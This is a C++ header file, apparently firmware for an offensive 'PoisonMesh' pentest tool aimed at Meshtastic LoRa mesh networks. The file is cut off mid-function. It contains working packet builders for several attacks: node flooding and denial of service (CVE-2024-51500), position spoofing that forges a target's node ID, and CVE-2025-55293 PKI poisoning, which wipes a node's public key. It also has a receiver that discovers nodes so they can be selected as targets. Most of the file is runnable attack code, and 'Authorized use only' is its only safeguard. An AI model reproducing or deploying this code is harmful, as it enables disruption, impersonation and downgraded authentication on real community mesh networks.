#pragma once
// PoisonMesh - Meshtastic LoRa pentest PoC launcher (by Teno). V2 port of the V1
// poisonMeshMenu() catalog AND the V1 pm:: protocol stack. The catalog (11 tools
// + About) is verbatim from V1; the protocol logic below (pm2:: namespace) is a
// faithful port of V1 src/poison_mesh.h: manual protobuf, AES-CTR with the
// Meshtastic public PSK, the packet/attack builders, HW models and region/preset
// tables. X25519 (mbedtls) is ported too for GhostMesh parity.
//
// TX now real for ALL tools. Flood Nodes, MeshGrow and Setup LoRa (RF) use the
// per-frame RUN runner; the interactive tools (Live Nodes, Namechange, Position
// Poison, Mesh Move, Mesh Impersonator, PKI Poison, ChattyMesh, GhostMesh) run
// their full V1 workflow (node-select / numInput / textInput / board picker)
// as blocking helpers driven by board().input from inside toolEnter() - the same
// pattern the Geofences module uses - then emit via plora::tx(). The RX NodeDB
// (parsers + discovery) is ported in pm2:: and lazy-allocated only while a tool
// runs (0 boot RAM, freed in exit()).
//
// CVE-2024-51500 (LoRa amp / DoS), CVE-2025-55293 (PKI key poisoning).
// Authorized use only.
#include <string.h>
#include <stdio.h>
#include <esp_system.h>           // esp_random()
#include "mbedtls/aes.h"
#include "mbedtls/ecp.h"
#include "mbedtls/ctr_drbg.h"
#include "mbedtls/entropy.h"
#include "poison_catalog.h"
#include "poison_radio.h"
#include "../../core/layout.h"

namespace evil {

// ===========================================================================
//  pm2:: - pure Meshtastic protocol logic (no UI), ported from V1 pm::
// ===========================================================================
namespace pm2 {

static const uint32_t BROADCAST_ADDR    = 0xFFFFFFFFUL;
static const uint8_t  DEFAULT_HOP_LIMIT = 7;
static const int      HEADER_SIZE        = 16;
static const uint8_t  SYNC_WORD          = 0x2B;   // Meshtastic LoRa sync word

// Channel hash per preset with the default public PSK (verified fw 2.7.x).
static const uint8_t CHANNEL_HASHES[] = {
  0x0E, 0x70, 0x77, 0x1F, 0x18, 0x08, 0x09, 0x0F, 0x37
};
inline uint8_t channel_hash(uint8_t preset_idx) {
  if (preset_idx >= sizeof(CHANNEL_HASHES)) return 0x08;
  return CHANNEL_HASHES[preset_idx];
}

#define PM_PORTNUM_TEXT_MESSAGE 1
#define PM_PORTNUM_POSITION     3
#define PM_PORTNUM_NODEINFO     4

struct __attribute__((packed)) PacketHeader {
  uint32_t to, from, id;
  uint8_t  flags, channel, next_hop, relay_node;
};

inline uint32_t random_node_id() {
  uint32_t id = esp_random();
  if (id == 0 || id == BROADCAST_ADDR) id = 0xDEADBEEFUL;
  return id;
}
inline uint32_t random_packet_id() { return esp_random(); }

inline uint32_t crc32_ieee(const uint8_t* data, size_t len) {
  uint32_t crc = 0xFFFFFFFFUL;
  for (size_t i = 0; i < len; i++) {
    crc ^= data[i];
    for (int b = 0; b < 8; b++) crc = (crc >> 1) ^ (0xEDB88320UL & (0 - (crc & 1)));
  }
  return crc ^ 0xFFFFFFFFUL;
}

// X25519 keypair (mbedtls) - used by GhostMesh node-id derivation.
inline bool x25519_keypair(uint8_t* pub_key, uint8_t* priv_key) {
  if (!pub_key || !priv_key) return false;
  mbedtls_ecp_group grp; mbedtls_mpi d; mbedtls_ecp_point Q;
  mbedtls_entropy_context entropy; mbedtls_ctr_drbg_context drbg;
  mbedtls_ecp_group_init(&grp); mbedtls_mpi_init(&d); mbedtls_ecp_point_init(&Q);
  mbedtls_entropy_init(&entropy); mbedtls_ctr_drbg_init(&drbg);
  const char* pers = "poisonmesh-ghost"; int ok = 0;
  do {
    if (mbedtls_ctr_drbg_seed(&drbg, mbedtls_entropy_func, &entropy,
          (const unsigned char*)pers, strlen(pers)) != 0) { ok = -1; break; }
    if (mbedtls_ecp_group_load(&grp, MBEDTLS_ECP_DP_CURVE25519) != 0) { ok = -1; break; }
    if (mbedtls_ecp_gen_keypair(&grp, &d, &Q, mbedtls_ctr_drbg_random, &drbg) != 0) { ok = -1; break; }
    if (mbedtls_mpi_write_binary(&d, priv_key, 32) != 0) { ok = -1; break; }
    size_t olen = 0;
    if (mbedtls_ecp_point_write_binary(&grp, &Q, MBEDTLS_ECP_PF_UNCOMPRESSED,
          &olen, pub_key, 32) != 0) { ok = -1; break; }
  } while (0);
  mbedtls_ctr_drbg_free(&drbg); mbedtls_entropy_free(&entropy);
  mbedtls_ecp_point_free(&Q); mbedtls_mpi_free(&d); mbedtls_ecp_group_free(&grp);
  return (ok == 0);
}

// ---- Manual protobuf writer (wire format) ---------------------------------
class ProtoWriter {
 public:
  uint8_t* buf; size_t cap, pos;
  ProtoWriter(uint8_t* b, size_t c) : buf(b), cap(c), pos(0) {}
  size_t size() const { return pos; }
  bool   ok()   const { return pos <= cap; }
  bool write_varint(uint64_t v) {
    do { if (pos >= cap) return false; uint8_t b = v & 0x7F; v >>= 7; if (v) b |= 0x80; buf[pos++] = b; } while (v);
    return true;
  }
  bool write_tag(uint32_t f, uint8_t wt) { return write_varint((f << 3) | wt); }
  bool write_field_uint32(uint32_t f, uint32_t v) { if (v == 0) return true; return write_tag(f, 0) && write_varint(v); }
  bool write_field_int32(uint32_t f, int32_t v) { if (v == 0) return true; return write_tag(f, 0) && write_varint((uint64_t)(uint32_t)v); }
  bool write_field_bytes(uint32_t f, const uint8_t* d, size_t n) {
    if (n == 0) return true;
    if (!write_tag(f, 2) || !write_varint(n) || pos + n > cap) return false;
    memcpy(buf + pos, d, n); pos += n; return true;
  }
  bool write_field_string(uint32_t f, const char* s) { return write_field_bytes(f, (const uint8_t*)s, strlen(s)); }
  bool write_field_fixed32(uint32_t f, uint32_t v) {
    if (!write_tag(f, 5) || pos + 4 > cap) return false; memcpy(buf + pos, &v, 4); pos += 4; return true;
  }
};

struct TxPacket { uint8_t data[256]; size_t len; bool valid; };

// Meshtastic public PSK (public LongFast channel).
static const uint8_t DEFAULT_PSK[16] = {
  0xd4, 0xf1, 0xbb, 0x3a, 0x20, 0x29, 0x07, 0x59,
  0xf0, 0xbc, 0xff, 0xab, 0xcf, 0x4e, 0x69, 0x01
};

inline void crypt_payload(uint8_t* payload, size_t len, uint32_t packet_id, uint32_t from_node) {
  if (len == 0) return;
  uint8_t nonce[16] = {0};
  nonce[0] = packet_id & 0xFF; nonce[1] = (packet_id >> 8) & 0xFF;
  nonce[2] = (packet_id >> 16) & 0xFF; nonce[3] = (packet_id >> 24) & 0xFF;
  nonce[8] = from_node & 0xFF; nonce[9] = (from_node >> 8) & 0xFF;
  nonce[10] = (from_node >> 16) & 0xFF; nonce[11] = (from_node >> 24) & 0xFF;
  mbedtls_aes_context aes; mbedtls_aes_init(&aes);
  mbedtls_aes_setkey_enc(&aes, DEFAULT_PSK, 128);
  uint8_t stream_block[16] = {0}; size_t nc_off = 0; uint8_t nonce_copy[16];
  memcpy(nonce_copy, nonce, 16);
  mbedtls_aes_crypt_ctr(&aes, len, &nc_off, nonce_copy, stream_block, payload, payload);
  mbedtls_aes_free(&aes);
}

inline size_t build_data(uint8_t* out, size_t cap, uint32_t portnum, const uint8_t* payload, size_t plen) {
  ProtoWriter w(out, cap);
  w.write_field_uint32(1, portnum);
  w.write_field_bytes(2, payload, plen);
  return w.ok() ? w.size() : 0;
}

inline void fill_header(PacketHeader& h, uint32_t from, uint32_t to, uint8_t hop, uint8_t ch) {
  memset(&h, 0, sizeof(h));
  h.to = to; h.from = from; h.id = random_packet_id();
  h.flags = (hop & 0x07) | ((hop & 0x07) << 5);
  h.channel = ch; h.relay_node = (uint8_t)(from & 0xFF);
}

inline TxPacket build_packet(uint32_t from, uint32_t to, uint32_t portnum,
                             const uint8_t* payload, size_t plen,
                             uint8_t hop = DEFAULT_HOP_LIMIT, uint8_t ch = 0x08) {
  TxPacket pkt; pkt.valid = false; pkt.len = 0;
  if (HEADER_SIZE + plen + 4 > sizeof(pkt.data)) return pkt;
  PacketHeader h; fill_header(h, from, to, hop, ch);
  memcpy(pkt.data, &h, HEADER_SIZE);
  size_t dl = build_data(pkt.data + HEADER_SIZE, sizeof(pkt.data) - HEADER_SIZE, portnum, payload, plen);
  if (dl == 0) return pkt;
  crypt_payload(pkt.data + HEADER_SIZE, dl, h.id, h.from);
  pkt.len = HEADER_SIZE + dl; pkt.valid = true;
  return pkt;
}

struct HWModel { uint32_t id; const char* name; };
static const HWModel HW_MODELS[] = {
  {4,"TBEAM"},{5,"HELTEC_V2_0"},{9,"RAK4631"},{10,"HELTEC_V2_1"},{13,"RAK11200"},
  {43,"HELTEC_V3"},{2,"TLORA_V1"},{1,"TLORA_V2"},{3,"TLORA_V2_1_1P6"},
  {16,"TLORA_T3_S3"},{7,"T_ECHO"},{25,"STATION_G1"},
};
#define PM_HW_MODELS_COUNT (sizeof(pm2::HW_MODELS)/sizeof(pm2::HW_MODELS[0]))
#define PM_HW_MODEL_TBEAM 4
inline uint32_t random_hw_model() { return HW_MODELS[esp_random() % PM_HW_MODELS_COUNT].id; }

static const uint32_t FLOOD_INTER_PKT_DELAY_MS[] = { 400,400,400,500,500,600,800,1000,1500 };
static const uint32_t FLOOD_TOTAL_MS_PER_PKT[]   = { 426,451,511,759,988,1749,3098,5071,9643 };
inline uint32_t flood_min_duration_s(uint32_t node_count, uint8_t preset_idx) {
  if (preset_idx >= 9) preset_idx = 5;
  uint32_t total_ms = node_count * FLOOD_TOTAL_MS_PER_PKT[preset_idx];
  return (total_ms / 1000) + 2;
}

inline size_t proto_build_user(uint8_t* out, size_t cap, uint32_t node_id,
                               const char* ln, const char* sn, uint32_t hw = PM_HW_MODEL_TBEAM,
                               const uint8_t* public_key = nullptr, size_t pubkey_len = 0) {
  char id_str[12]; snprintf(id_str, sizeof(id_str), "!%08x", node_id);
  uint8_t mac[6] = { 0x00, 0x11, (uint8_t)(node_id >> 24), (uint8_t)(node_id >> 16),
                     (uint8_t)(node_id >> 8), (uint8_t)node_id };
  ProtoWriter w(out, cap);
  w.write_field_string(1, id_str);
  w.write_field_string(2, ln);
  w.write_field_string(3, sn);
  w.write_field_bytes(4, mac, 6);
  w.write_field_uint32(5, hw);
  w.write_field_uint32(7, 1);   // role = CLIENT
  if (public_key && pubkey_len > 0) w.write_field_bytes(8, public_key, pubkey_len);
  return w.ok() ? w.size() : 0;
}

inline bool write_sfixed32(ProtoWriter& w, uint32_t f, int32_t v) {
  if (!w.write_tag(f, 5) || w.pos + 4 > w.cap) return false;
  memcpy(w.buf + w.pos, &v, 4); w.pos += 4; return true;
}

inline size_t proto_build_position(uint8_t* out, size_t cap, float lat, float lon,
                                   int32_t alt = 0, uint32_t ts = 0) {
  int32_t lat_i = (int32_t)(lat * 1e7f), lon_i = (int32_t)(lon * 1e7f);
  if (ts == 0) ts = 1735689600UL + (millis() / 1000);
  ProtoWriter w(out, cap);
  write_sfixed32(w, 1, lat_i);
  write_sfixed32(w, 2, lon_i);
  if (alt != 0) w.write_field_int32(3, alt);
  w.write_field_fixed32(4, ts);
  w.write_field_uint32(5, 1);    // LOC_MANUAL
  w.write_field_uint32(23, 32);  // precision_bits
  return w.ok() ? w.size() : 0;
}

// Flood builder: one phantom NODEINFO with random name / hw / position.
inline TxPacket attack_flood_node(uint8_t ch) {
  uint32_t fid = random_node_id();
  char ln[24], sn[5];
  snprintf(ln, sizeof(ln), "Node-%04X", (uint16_t)fid);
  snprintf(sn, sizeof(sn), "%04X", (uint16_t)fid);
  uint8_t ub[128];
  size_t ul = proto_build_user(ub, sizeof(ub), fid, ln, sn, random_hw_model());
  if (ul == 0) { TxPacket p; p.valid = false; p.len = 0; return p; }
  return build_packet(fid, BROADCAST_ADDR, PM_PORTNUM_NODEINFO, ub, ul, DEFAULT_HOP_LIMIT, ch);
}

// Position spoof: a POSITION frame whose header `from` is the target node id.
inline TxPacket attack_position_poison(uint32_t target_id, float lat, float lon,
                                       int32_t alt = 0, uint8_t ch = 0x08) {
  uint8_t pb[64];
  size_t pl = proto_build_position(pb, sizeof(pb), lat, lon, alt, (uint32_t)(millis() / 1000));
  if (pl == 0) { TxPacket p; p.valid = false; p.len = 0; return p; }
  return build_packet(target_id, BROADCAST_ADDR, PM_PORTNUM_POSITION, pb, pl, DEFAULT_HOP_LIMIT, ch);
}

// CVE-2025-55293: re-announce the target node with an all-zero public key (8),
// wiping its stored PKI key so the mesh falls back to unauthenticated traffic.
inline TxPacket attack_pki_poison(uint32_t target_id, const char* ln, const char* sn,
                                  uint8_t ch = 0x08) {
  uint8_t empty_key[32] = {0};
  uint8_t ub[128];
  size_t ul = proto_build_user(ub, sizeof(ub), target_id, ln, sn, PM_HW_MODEL_TBEAM, empty_key, 32);
  if (ul == 0) { TxPacket p; p.valid = false; p.len = 0; return p; }
  return build_packet(target_id, BROADCAST_ADDR, PM_PORTNUM_NODEINFO, ub, ul, DEFAULT_HOP_LIMIT, ch);
}

// Preset destinations for Position Poison / Mesh Move (public coordinates).
struct Dest { const char* name; float lat; float lon; int32_t alt; };
static const Dest DESTS[] = {
  { "Islas Malvinas", -51.7963f,  -59.5236f,   0 },
  { "Egipto",          29.9792f,   31.1342f,  60 },
  { "Australia",      -25.2744f,  133.7751f, 300 },
  { "Roma",            41.8902f,   12.4922f,  21 },
};
static const uint8_t DEST_COUNT = 4;

// ---- RX parser + NodeDB (ported from V1 pm::) -----------------------------
#define PM_MAX_PAYLOAD 237
struct RawPacket { uint8_t data[256]; size_t len; float rssi; float snr; uint32_t timestamp; };

struct DiscoveredNode {
  uint32_t node_id;
  char     long_name[40];
  char     short_name[8];
  float    lat, lon;
  int32_t  alt;
  uint8_t  public_key[32];
  uint8_t  pubkey_len;
  int16_t  rssi;
  float    snr;
  uint32_t last_seen;
  bool     has_position;
  bool     has_pubkey;
};

class ProtoReader {
 public:
  const uint8_t* buf; size_t len, pos;
  ProtoReader(const uint8_t* b, size_t l) : buf(b), len(l), pos(0) {}
  bool at_end() const { return pos >= len; }
  bool read_varint(uint64_t& v) {
    v = 0; int sh = 0;
    while (pos < len) { uint8_t b = buf[pos++]; v |= (uint64_t)(b & 0x7F) << sh; if (!(b & 0x80)) return true; sh += 7; if (sh >= 64) return false; }
    return false;
  }
  bool read_fixed32(uint32_t& v) {
    if (pos + 4 > len) return false;
    v = (uint32_t)buf[pos] | ((uint32_t)buf[pos+1] << 8) | ((uint32_t)buf[pos+2] << 16) | ((uint32_t)buf[pos+3] << 24);
    pos += 4; return true;
  }
  bool read_tag(uint32_t& f, uint8_t& wt) { uint64_t t; if (!read_varint(t)) return false; f = (uint32_t)(t >> 3); wt = (uint8_t)(t & 0x07); return f > 0; }
  bool skip_field(uint8_t wt) {
    uint64_t t;
    switch (wt) {
      case 0: return read_varint(t);
      case 1: if (pos + 8 > len) return false; pos += 8; return true;
      case 2: if (!read_varint(t)) return false; if (t > (uint64_t)(len - pos)) return false; pos += (size_t)t; return true;
      case 5: if (pos + 4 > len) return false; pos += 4; return true;
      default: return false;
    }
  }
  bool read_bytes(uint8_t* out, size_t cap, size_t& olen) {
    uint64_t sz; if (!read_varint(sz)) return false;
    if (sz > cap || pos + sz > len) { pos += sz; olen = 0; return false; }
    memcpy(out, buf + pos, (size_t)sz); olen = (size_t)sz; pos += (size_t)sz; return true;
  }
  bool read_string(char* out, size_t cap) {
    uint64_t sz; if (!read_varint(sz)) return false;
    if (sz > (uint64_t)(len - pos)) return false;  // wrap-safe bound (pos <= len invariant)
    size_t cp = (sz < cap - 1) ? (size_t)sz : cap - 1;
    memcpy(out, buf + pos, cp); out[cp] = 0; pos += (size_t)sz; return true;
  }
};

struct MeshData { uint32_t portnum; uint8_t payload[PM_MAX_PAYLOAD]; size_t payload_len; };

inline bool parse_header(const uint8_t* d, size_t len, PacketHeader& h) {
  if (len < HEADER_SIZE) return false;
  memcpy(&h, d, HEADER_SIZE); return true;
}
inline bool parse_data(const uint8_t* d, size_t len, MeshData& out) {
  if (len < HEADER_SIZE) return false;
  ProtoReader r(d + HEADER_SIZE, len - HEADER_SIZE);
  out.portnum = 0; out.payload_len = 0;
  while (!r.at_end()) {
    uint32_t f; uint8_t wt; if (!r.read_tag(f, wt)) break;
    if      (f == 1 && wt == 0) { uint64_t v; r.read_varint(v); out.portnum = (uint32_t)v; }
    else if (f == 2 && wt == 2) { r.read_bytes(out.payload, sizeof(out.payload), out.payload_len); }
    else r.skip_field(wt);
  }
  return out.portnum != 0;
}
inline bool parse_user(const uint8_t* p, size_t len, DiscoveredNode& n) {
  ProtoReader r(p, len);
  while (!r.at_end()) {
    uint32_t f; uint8_t wt; if (!r.read_tag(f, wt)) break;
    switch (f) {
      case 2: r.read_string(n.long_name, sizeof(n.long_name)); break;
      case 3: r.read_string(n.short_name, sizeof(n.short_name)); break;
      case 8: { size_t kl; if (r.read_bytes(n.public_key, 32, kl)) { n.pubkey_len = (uint8_t)kl; n.has_pubkey = (kl > 0); } } break;
      default: r.skip_field(wt); break;
    }
  }
  return strlen(n.long_name) > 0;
}
inline bool parse_position(const uint8_t* p, size_t len, DiscoveredNode& n) {
  ProtoReader r(p, len); int32_t lat_i = 0, lon_i = 0;
  while (!r.at_end()) {
    uint32_t f; uint8_t wt; if (!r.read_tag(f, wt)) break;
    uint64_t v; uint32_t fx;
    switch (f) {
      case 1: if (wt == 5 && r.read_fixed32(fx)) lat_i = (int32_t)fx; else r.skip_field(wt); break;
      case 2: if (wt == 5 && r.read_fixed32(fx)) lon_i = (int32_t)fx; else r.skip_field(wt); break;
      case 3: r.read_varint(v); n.alt = (int32_t)(uint32_t)v; break;
      default: r.skip_field(wt); break;
    }
  }
  if (lat_i == 0 && lon_i == 0) return false;
  n.lat = (float)lat_i / 1e7f; n.lon = (float)lon_i / 1e7f; n.has_position = true; return true;
}

#define PM_NODEDB_MAX_NODES 32
class NodeDB {
 public:
  DiscoveredNode nodes[PM_NODEDB_MAX_NODES];
  uint8_t count = 0;
  int find(uint32_t id) const { for (int i = 0; i < count; i++) if (nodes[i].node_id == id) return i; return -1; }
  int upsert(uint32_t id) {
    int idx = find(id); if (idx >= 0) return idx;
    if (count >= PM_NODEDB_MAX_NODES) { memmove(&nodes[0], &nodes[1], sizeof(DiscoveredNode) * (PM_NODEDB_MAX_NODES - 1)); count = PM_NODEDB_MAX_NODES - 1; }
    idx = count++; memset(&nodes[idx], 0, sizeof(DiscoveredNode)); nodes[idx].node_id = id; return idx;
  }
  bool process_packet(const RawPacket& pkt) {
    if (pkt.len < HEADER_SIZE) return false;
    PacketHeader h; if (!parse_header(pkt.data, pkt.len, h)) return false;
    if (h.from == BROADCAST_ADDR || h.from == 0) return false;
    uint8_t dec[256]; size_t plen = pkt.len - HEADER_SIZE;
    if (plen == 0 || plen > sizeof(dec)) return false;
    memcpy(dec, pkt.data + HEADER_SIZE, plen);
    crypt_payload(dec, plen, h.id, h.from);
    uint8_t full[256]; memcpy(full, pkt.data, HEADER_SIZE); memcpy(full + HEADER_SIZE, dec, plen);
    MeshData md; if (!parse_data(full, pkt.len, md)) return false;
    int idx = upsert(h.from);
    nodes[idx].rssi = (int16_t)pkt.rssi; nodes[idx].snr = pkt.snr; nodes[idx].last_seen = pkt.timestamp;
    if      (md.portnum == PM_PORTNUM_NODEINFO && md.payload_len > 0) parse_user(md.payload, md.payload_len, nodes[idx]);
    else if (md.portnum == PM_PORTNUM_POSITION && md.payload_len > 0) parse_position(md.payload, md.payload_len, nodes[idx]);
    if (strlen(nodes[idx].long_name) == 0) {
      snprintf(nodes[idx].long_name, sizeof(nodes[idx].long_name), "!%08x", h.from);
      snprintf(nodes[idx].short_name, sizeof(nodes[idx].short_name), "%04x", (uint16_t)h.from);
    }
    return true;
  }
  void clear() { count = 0; }
};

// ---- Regions / presets (public data) --------------------------------------
struct MeshRegion { const char* name; float freqStart, freqEnd; uint8_t maxPower; };
struct MeshPreset { const char* name; float bwKHz; uint8_t sf, cr; };

static const MeshPreset PRESETS[] = {
  {"ShortTurbo",500.0f,7,5},{"ShortFast",250.0f,7,5},{"ShortSlow",250.0f,8,6},
  {"MediumFast",250.0f,9,7},{"MediumSlow",250.0f,10,7},{"LongFast",250.0f,11,8},
  {"LongModerate",125.0f,11,8},{"LongSlow",125.0f,12,8},{"VeryLongSlow",62.5f,12,8},
};
static const uint8_t NUM_PRESETS = sizeof(PRESETS)/sizeof(PRESETS[0]);

static const MeshRegion REGIONS[] = {
  {"US",902.0f,928.0f,30},{"EU_868",869.4f,869.65f,16},{"EU_433",433.0f,434.0f,12},
  {"ANZ",915.0f,928.0f,30},{"RU",868.7f,869.2f,20},{"KR",920.0f,923.0f,23},
  {"TW",920.0f,925.0f,30},{"IN",865.0f,867.0f,30},{"NZ_865",864.0f,868.0f,36},
  {"TH",920.0f,925.0f,16},{"UA_868",868.0f,868.6f,14},{"UA_433",433.0f,434.0f,12},
  {"MY_919",919.0f,924.0f,20},{"MY_433",433.0f,434.0f,12},{"SG_923",917.0f,925.0f,16},
  {"JP",920.8f,927.8f,16},
};
static const uint8_t NUM_REGIONS = sizeof(REGIONS)/sizeof(REGIONS[0]);

inline uint16_t calc_num_slots(uint8_t r, uint8_t p) {
  if (r >= NUM_REGIONS || p >= NUM_PRESETS) return 1;
  float band = REGIONS[r].freqEnd - REGIONS[r].freqStart;
  float bw = PRESETS[p].bwKHz / 1000.0f;
  if (bw <= 0.0f) return 1;
  uint16_t n = (uint16_t)(band / bw); return n ? n : 1;
}
inline float calc_freq_mhz(uint8_t r, uint8_t p, uint16_t slot) {
  if (r >= NUM_REGIONS || p >= NUM_PRESETS) return 0.0f;
  uint16_t ns = calc_num_slots(r, p);
  if (slot == 0 || slot > ns) slot = 1;
  float bw = PRESETS[p].bwKHz / 1000.0f;
  return REGIONS[r].freqStart + bw * ((float)slot - 0.5f);
}

}  // namespace pm2

// ===========================================================================
//  PoisonMeshModule - catalog + live runners
// ===========================================================================
class PoisonMeshModule : public PoisonCatalogModule {
 public:
  PoisonMeshModule()
    : PoisonCatalogModule("PoisonMesh", "PoisonMeshtastic", kEntries, kCount) {}

 protected:
  bool toolEnter(Context& ctx, int idx) override {
    switch (idx) {
      case 0:  runLive(ctx);         run_ = R_NONE; return true;  // Live Nodes
      case 1:  runFlood(ctx);        run_ = R_NONE; return true;  // Flood Nodes
      case 2:  return startTx(ctx, R_GROW);      // MeshGrow
      case 3:  runNamechange(ctx);   run_ = R_NONE; return true;  // Namechange
      case 4:  runPosition(ctx);     run_ = R_NONE; return true;  // Position Poison
      case 5:  runMeshMove(ctx);     run_ = R_NONE; return true;  // Mesh Move
      case 6:  runImpersonator(ctx); run_ = R_NONE; return true;  // Mesh Impersonator
      case 7:  runPki(ctx);          run_ = R_NONE; return true;  // PKI Poison
      case 8:  runChatty(ctx);       run_ = R_NONE; return true;  // ChattyMesh
      case 9:  runGhost(ctx);        run_ = R_NONE; return true;  // GhostMesh
      case 10: run_ = R_SETUP; setupField_ = 0; drawSetup(ctx); return true;  // Setup LoRa (RF)
      default: return false;                     // not ported -> phase-2 card
    }
  }

  Tick toolLoop(Context& ctx) override {
    switch (run_) {
      case R_MSG:   if (ctx.nav != Nav::NONE || ctx.key) return Tick::DONE; return Tick::CONTINUE;
      case R_SETUP: return loopSetup(ctx);
      case R_FLOOD: return loopFlood(ctx);
      case R_GROW:  return loopGrow(ctx);
      default:      return Tick::DONE;
    }
  }

  void toolExit(Context& ctx) override {
    (void)ctx;
    if (run_ == R_FLOOD || run_ == R_GROW) plora::end();
    run_ = R_NONE;
  }

  // Release the RX NodeDB when leaving the whole launcher (0 boot RAM, V1 parity).
  void exit(Context& ctx) override {
    PoisonCatalogModule::exit(ctx);
    if (db_) { free(db_); db_ = nullptr; }
  }

  // Peak heap: the lazily-allocated NodeDB (~3.4 KB) plus the RadioLib SX1262.
  uint16_t heapBudgetK() const override { return 14; }

 private:
  enum Run { R_NONE, R_MSG, R_SETUP, R_FLOOD, R_GROW };
  Run      run_ = R_NONE;
  // config (V1 defaults: US / LongFast / slot 20)
  int      regionIdx_ = 0, presetIdx_ = 5, slot_ = 20, setupField_ = 0;
  bool     configured_ = false;
  uint32_t sent_ = 0, lastTx_ = 0, lastDraw_ = 0;
  bool     growActive_ = false;
  char     msg_[48] = "";
  // RX NodeDB: lazy-alloc'd on first RX tool, freed on exit (0 boot RAM, V1 parity).
  pm2::NodeDB* db_ = nullptr;
  uint32_t attackerId_ = 0;
  // Persistent GhostMesh phantom node (whole session).
  bool     ghostExists_ = false;
  uint32_t ghostId_ = 0, ghostHw_ = 0;
  char     ghostLong_[24] = "", ghostShort_[5] = "";
  uint8_t  ghostPub_[32] = {0};

  float curFreq() const { return pm2::calc_freq_mhz(regionIdx_, presetIdx_, slot_); }

  // ---- RX helpers (node discovery shared by Live/Namechange/Move/...) ----
  bool ensureDb() { if (!db_) db_ = (pm2::NodeDB*)calloc(1, sizeof(pm2::NodeDB)); return db_ != nullptr; }
  void ensureAttacker() { if (attackerId_ == 0) attackerId_ = pm2::random_node_id(); }

  // Bring the SX1262 up for the current config and start RX. Returns false (and
  // shows a card) if not configured or the HAT radio is missing.
  bool radioUp(Context& ctx) {
    if (!configured_) { waitCard(ctx, "PoisonMesh", "Configure Setup LoRa (RF) first", 0xFD20); return false; }
    const pm2::MeshPreset& p = pm2::PRESETS[presetIdx_];
    int8_t pwr = (int8_t)pm2::REGIONS[regionIdx_].maxPower; if (pwr > 22) pwr = 22;
    if (!plora::begin(curFreq(), p.bwKHz, p.sf, p.cr, pm2::SYNC_WORD, pwr, 16, 2)) {
      waitCard(ctx, "PoisonMesh", "SX1262 radio not detected", 0xF800); return false;
    }
    plora::startRx();
    return true;
  }
  void pumpRx() {
    if (!db_ || !plora::available()) return;
    pm2::RawPacket pkt; int rssi = 0;
    int n = plora::read(pkt.data, sizeof(pkt.data), &rssi);
    if (n > 0) { pkt.len = n; pkt.rssi = rssi; pkt.snr = 0; pkt.timestamp = millis(); db_->process_packet(pkt); }
  }
  bool stopReq() { Input* in = board().input; in->update(); return in->next() == Nav::BACK; }

  // V1 selectNode(): blocking node picker that keeps receiving in the background.
  int selectNode(Context& ctx, const char* title) {
    Input* in = board().input; int sel = 0, top = 0; bool redraw = true; uint32_t lastDraw = 0;
    const int rowH = lay::px(ctx.display, 12), vis = 9, headerY = lay::px(ctx.display, 15);
    waitRelease(in);
    for (;;) {
      pumpRx();
      in->update();
      switch (in->next()) {
        case Nav::BACK:   return -1;
        case Nav::UP:     if (sel > 0) sel--; redraw = true; break;
        case Nav::DOWN:   if (sel < db_->count - 1) sel++; redraw = true; break;
        case Nav::SELECT: if (db_->count > 0) return sel; break;
        default: break;
      }
      if (sel < top) top = sel; if (sel >= top + vis) top = sel - vis + 1;
      if (redraw || millis() - lastDraw > 400) {
        redraw = false; lastDraw = millis();
        Display& d = ctx.display; d.clear(color::Black);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, title);
        if (db_->count == 0) { d.setText(theme().menuTextUnfoc, color::Black, lay::body(d)); d.text(lay::px(d, 5), headerY, "Listening for nodes..."); }
        else for (int i = 0; i < vis; i++) {
          int idx = top + i; if (idx >= db_->count) break;
          int y = headerY + i * rowH;
          if (idx == sel) { d.fillRect(0, y, d.width(), rowH, theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::body(d)); }
          else d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
          d.text(lay::px(d, 5), y + lay::px(d, 1), db_->nodes[idx].long_name);
        }
        d.flush();
      }
      delay(30);
    }
  }

  void attackHeader(Context& ctx, const char* name) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, name);
    d.setText(theme().menuTextUnfoc, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 11), "` = stop");
    d.flush();
  }
  void attackCount(Context& ctx, uint32_t sent) {
    Display& d = ctx.display; d.fillRect(0, lay::px(d, 20), d.width(), lay::px(d, 20), color::Black);
    d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
    char b[24]; snprintf(b, sizeof(b), "Sent: %lu", (unsigned long)sent); d.text(lay::px(d, 5), lay::px(d, 24), b); d.flush();
  }

  // ---- Live Nodes (passive RX list) ----
  void runLive(Context& ctx) {
    if (!ensureDb() || !radioUp(ctx)) { plora::end(); return; }
    Input* in = board().input; int top = 0; uint32_t lastDraw = 0;
    waitRelease(in);
    for (;;) {
      pumpRx();
      in->update();
      Nav n = in->next();
      if (n == Nav::BACK || n == Nav::SELECT) break;
      if (n == Nav::UP)   { if (top > 0) top--; }
      if (n == Nav::DOWN) { if (top + 1 < db_->count) top++; }
      if (millis() - lastDraw > 400) {
        lastDraw = millis();
        const int rowH = lay::px(ctx.display, 12), vis = 8, headerY = lay::px(ctx.display, 16);
        Display& d = ctx.display; d.clear(color::Black);
        char hd[28]; snprintf(hd, sizeof(hd), "Live Nodes  %u", db_->count);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, hd);
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        if (db_->count == 0) d.text(lay::px(d, 5), headerY, "Listening for nodes...");
        else {
          if (top > db_->count - 1) top = db_->count - 1; if (top < 0) top = 0;
          for (int i = 0; i < vis; i++) {
            int idx = top + i; if (idx >= db_->count) break;
            pm2::DiscoveredNode& nd = db_->nodes[idx];
            uint32_t age = (millis() - nd.last_seen) / 1000;
            char b[42]; snprintf(b, sizeof(b), "%-12.12s %ddBm %lus%s", nd.long_name, nd.rssi, (unsigned long)age, nd.has_position ? " G" : "");
            d.text(lay::px(d, 5), headerY + i * rowH, b);
          }
        }
        d.setText(0x5AEB, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 11), "UP/DN scroll  ` stop");
        d.flush();
      }
      delay(30);
    }
    plora::end();
  }

  // ---- Namechange ----
  void runNamechange(Context& ctx) {
